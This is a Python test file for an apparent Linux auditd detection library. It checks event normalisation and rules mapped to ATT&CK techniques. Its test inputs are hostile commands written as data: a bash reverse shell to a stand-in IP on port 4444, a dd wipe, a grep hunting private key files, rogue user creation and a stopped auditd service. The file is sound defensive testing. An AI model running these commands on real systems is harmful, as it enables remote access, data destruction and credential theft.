"""REAL-LINUX-1: real-world auditd forms and the Linux detectors
(hand-written records; no third-party data in tests)."""
from umbra_core import agnostic, ocsf


def _norm(text):
    return ocsf.normalise(text)["events"]


def test_interpreted_format_and_proctitle_without_execve():
    ev = _norm(
        "type=SYSCALL msg=audit(04/16/2025 10:15:35.891:100246) : arch=x86_64 syscall=execve success=yes "
        "exit=0 a0=0x1 items=2 ppid=4 pid=5 auid=ubuntu uid=root comm=crontab exe=/usr/bin/crontab key=rootcmd\n"
        "type=PROCTITLE msg=audit(02/20/2025 10:00:25.194:44535) : proctitle=/sbin/useradd -d /home/x -s /bin/bash x\n"
        "type=PROCTITLE msg=audit(1722950859.318:7037): proctitle=7375646F0075736572616464006D616C776172655F75736572\n")
    procs = [e for e in ev if e["class_uid"] == 1007]
    cmds = {e["cmd_line"] for e in procs}
    assert "/sbin/useradd -d /home/x -s /bin/bash x" in cmds
    assert "sudo useradd malware_user" in cmds
    cr = next(e for e in procs if e["cmd_line"] == "crontab")
    assert cr["user"] == "ubuntu" and cr["process_path"] == "/usr/bin/crontab" and cr["day"] == "2025-04-16"
    assert sum(1 for e in ev if e["class_uid"] == 99) == 3      # one rule view per record


def test_numeric_fields_are_not_hex_decoded():
    ev = _norm('type=EXECVE msg=audit(1722950859.318:7040): argc=73 a0="ls"\n'
               'type=SYSCALL msg=audit(1722950859.318:7040): syscall=59 auid=1000 exe="/usr/bin/ls" comm="ls"\n')
    assert any(e["class_uid"] == 1007 and e["process"] == "ls" for e in ev)


def _proc(cmd, user="alice", day="2026-01-10"):
    return {"class_uid": 1007, "day": day, "user": user, "cmd_line": cmd, "process": cmd.split()[0]}


def test_linux_rules_first_use_and_strength():
    ctx = {"first_scored_day": "2026-01-08"}
    ev = [_proc("useradd bob", day="2026-01-01"), _proc("useradd eve"), _proc("dd of=x.bin if=/dev/zero"),
          _proc("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"), _proc(r"grep -E .*\.pem$|.*\.gpg$ -r /home")]
    got = {(f["sub"], f["family"]) for f in agnostic.linux_cmd(ev, ctx)}
    assert ("T1136.001", "linux_admin") not in got          # alice used useradd in her baseline
    assert ("T1485", "rule") in got and ("T1059.004", "rule") in got
    assert ("T1552.004", "linux_admin") in got
    assert not agnostic.linux_cmd([_proc("ls -la /tmp"), _proc("crontab -l")], ctx)


def test_security_service_stop_and_sensitive_path():
    ev = _norm("type=SERVICE_STOP msg=audit(1722965459.146:15207): pid=1 uid=0 auid=4294967295 ses=4294967295 "
               "subj=unconfined msg='unit=auditd comm=\"systemd\" exe=\"/usr/lib/systemd/systemd\" res=success'\n"
               "type=SERVICE_STOP msg=audit(1722965460.146:15208): pid=1 uid=0 auid=4294967295 "
               "msg='unit=nginx comm=\"systemd\" res=success'\n"
               "type=PATH msg=audit(1723041230.040:12555): item=1 name=\"/etc/sudoers\" inode=995 nametype=NORMAL\n")
    ctx = {"first_scored_day": "2000-01-01"}
    stops = agnostic.linux_security_stop(ev, ctx)
    assert [(f["sub"], f["evidence"]["unit"]) for f in stops] == [("T1685.004", "auditd")]
    paths = agnostic.linux_sensitive_path(ev, ctx)
    assert [f["sub"] for f in paths] == ["T1548.003"] and paths[0]["family"] == "linux_admin"
